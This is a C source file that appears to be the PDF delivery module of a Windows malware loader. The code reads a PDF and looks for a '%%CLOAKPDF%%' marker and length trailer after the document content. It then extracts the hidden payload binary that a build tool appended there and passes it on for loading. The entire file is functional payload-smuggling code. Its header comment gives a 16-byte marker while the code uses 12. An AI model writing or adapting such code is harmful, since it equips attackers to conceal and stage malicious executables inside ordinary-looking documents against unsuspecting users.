#include "Windows.h"
#include "loader_types.h"
#include "delivery/pdf.h"
#include "instance.h"
#include "lib/cstdlib.h"
#include "lib/log.h"

// Trailer layout appended after the PDF content by the build generator:
//   [encoded payload][16-byte marker][DWORD payload length]
#define PDF_MARKER_SIZE 12
#define PDF_TRAILER_SIZE (PDF_MARKER_SIZE + sizeof(DWORD))

static const BYTE PDF_MARKER[PDF_MARKER_SIZE] = {
    '%', '%', 'C', 'L', 'O', 'A', 'K', 'P', 'D', 'F', '%', '%'
};

static BOOL pdf_marker_matches(IN const BYTE *tail) {
    for (DWORD i = 0; i < PDF_MARKER_SIZE; i++) {
        if (tail[i] != PDF_MARKER[i]) return FALSE;
    }
    return TRUE;
}

Result fetch_impl(IN PInstance inst, OUT PBYTE *binary, OUT SIZE_T *bin_len) {
    HANDLE hFile = INVALID_HANDLE_VALUE;
    PBYTE file_buffer = NULL;
    PBYTE payload = NULL;
    LARGE_INTEGER file_size;
    DWORD file_len = 0;
    DWORD payload_len = 0;
    const BYTE *tail = NULL;
    DWORD bytes_read = 0;
    Result r = RESULT_OK;
    CHAR path[DELIVERY_PDF_SIZE] = {0};

    if (!inst || !binary || !bin_len) {
        return RESULT_APP("invalid PDF delivery parameters");
    }
    *binary = NULL;
    *bin_len = 0;
    r = instance_get_exact(inst, DELIVERY_PDF_KEY, path, sizeof(path));
    if (RESULT_FAILED(r) || !path[0]) return RESULT_FAILED(r) ? r : RESULT_APP("empty delivery PDF path");

    hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        return RESULT_WINAPI("CreateFileA");
    }

    if (!GetFileSizeEx(hFile, &file_size)) {
        r = RESULT_WINAPI("GetFileSizeEx");
        goto cleanup;
    }
    if (file_size.QuadPart < (LONGLONG)(PDF_TRAILER_SIZE + 1) || file_size.QuadPart > (LONGLONG)MAXDWORD) {
        r = RESULT_APP("PDF does not contain a payload");
        goto cleanup;
    }
    file_len = (DWORD)file_size.QuadPart;

    file_buffer = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, file_len);
    if (!file_buffer) {
        r = RESULT_APP("failed to allocate delivery buffer");
        goto cleanup;
    }

    if (!ReadFile(hFile, file_buffer, file_len, &bytes_read, NULL) || bytes_read != file_len) {
        r = RESULT_WINAPI("ReadFile");
        goto cleanup;
    }

    tail = file_buffer + (file_len - PDF_TRAILER_SIZE);
    if (!pdf_marker_matches(tail)) {
        r = RESULT_APP("PDF payload marker not found");
        goto cleanup;
    }

    mem_cpy(&payload_len, tail + PDF_MARKER_SIZE, sizeof(payload_len));
    if (payload_len == 0 || (ULONGLONG)payload_len + PDF_TRAILER_SIZE > (ULONGLONG)file_len) {
        r = RESULT_APP("PDF payload length is out of range");
        goto cleanup;
    }

    payload = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, payload_len);
    if (!payload) {
        r = RESULT_APP("failed to allocate payload buffer");
        goto cleanup;
    }
    mem_cpy(payload, tail - payload_len, payload_len);

    *binary = payload;
    *bin_len = payload_len;
    payload = NULL;

    DSUCC("Extracted %lu bytes from %s", payload_len, path);
    if (payload_len >= 2) {
        DINFO("First bytes: %x %x", (*binary)[0], (*binary)[1]);
    } else {
        DINFO("First byte: %x", (*binary)[0]);
    }

cleanup:
    RtlSecureZeroMemory(path, sizeof(path));
    if (payload) HeapFree(GetProcessHeap(), 0, payload);
    if (file_buffer) HeapFree(GetProcessHeap(), 0, file_buffer);
    if (hFile != INVALID_HANDLE_VALUE) CloseHandle(hFile);

    return r;
}

void delivery_cleanup(IN PInstance inst, IN PBYTE binary, IN SIZE_T bin_len) {
    (void)inst;
    (void)bin_len;
    if (binary) HeapFree(GetProcessHeap(), 0, binary);
}
